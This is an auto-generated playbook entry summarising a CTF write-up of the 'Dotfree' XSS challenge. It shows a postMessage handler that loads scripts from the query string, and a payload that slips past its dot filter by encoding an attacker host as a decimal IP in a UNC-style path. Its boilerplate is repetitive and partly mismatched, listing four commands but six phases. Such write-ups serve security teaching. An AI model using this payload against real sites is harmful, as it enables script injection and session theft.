# Dotfree (web, 48 solved, 105p)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-93C3BDE5D6DD85AB`
> Repository: p4-team/ctf
> Original path: 2018-07-28-real-world-quals/web_dotfree/README.md
> Source: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2018-07-28-real-world-quals/web_dotfree/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** 2018 07 28 Real World Quals
**Difficulty:** 

## Description

Public 2018 07 28 real world quals write-up for Dotfree (web, 48 solved, 105p).

## Concept

Public 2018 07 28 real world quals write-up for Dotfree (web, 48 solved, 105p).

## Objective

Reproduce the documented solution for Dotfree (web, 48 solved, 105p) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

file

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

**Expected:** All the IP addresses and domain names have dots, but can you hack without dot?

http://{target_ip}/

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```javascript
function lls(src) {
        var el = document.createElement('script');
        if (el) {
            el.setAttribute('type', 'text/javascript');
            el.src = src;
            document.body.appendChild(el);
        }
    };

    function lce(doc, def, parent) {
    // ...
    };
    window.addEventListener('message', function (e) {
        if (e.data.iframe) {
            if (e.data.iframe && e.data.iframe.value.indexOf('.') == -1 && e.data.iframe.value.indexOf("//") == -1 && e.data.iframe.value.indexOf("。") == -1 && e.data.iframe.value && typeof(e.data.iframe != 'object')) {
                if (e.data.iframe.type == "iframe") {
                    lce(doc, ['iframe', 'width', '0', 'height', '0', 'src', e.data.iframe.value], parent);
                } else {
                    lls(e.data.iframe.value)
                }
            }
        }
    }, false);
    window.onload = function (ev) {
        postMessage(JSON.parse(decodeURIComponent(location.search.substr(1))), '*')
    }
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

Documented artifact:
?{"iframe":{"value":"something"}}

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

Documented artifact:
sasza.net -> {target_ip} -> 1295505720

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

Documented artifact:
http://{target_ip}/?{"iframe":{"value":"\\\\1295505720"}}

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

Documented artifact:
<REDACTED_FLAG>

## Source

- Repository: `p4-team/ctf`
- Path: `2018-07-28-real-world-quals/web_dotfree/README.md`
- Commit: `d7862e2c995fb04599a71f601d3fdababf52934b`
- URL: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2018-07-28-real-world-quals/web_dotfree/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
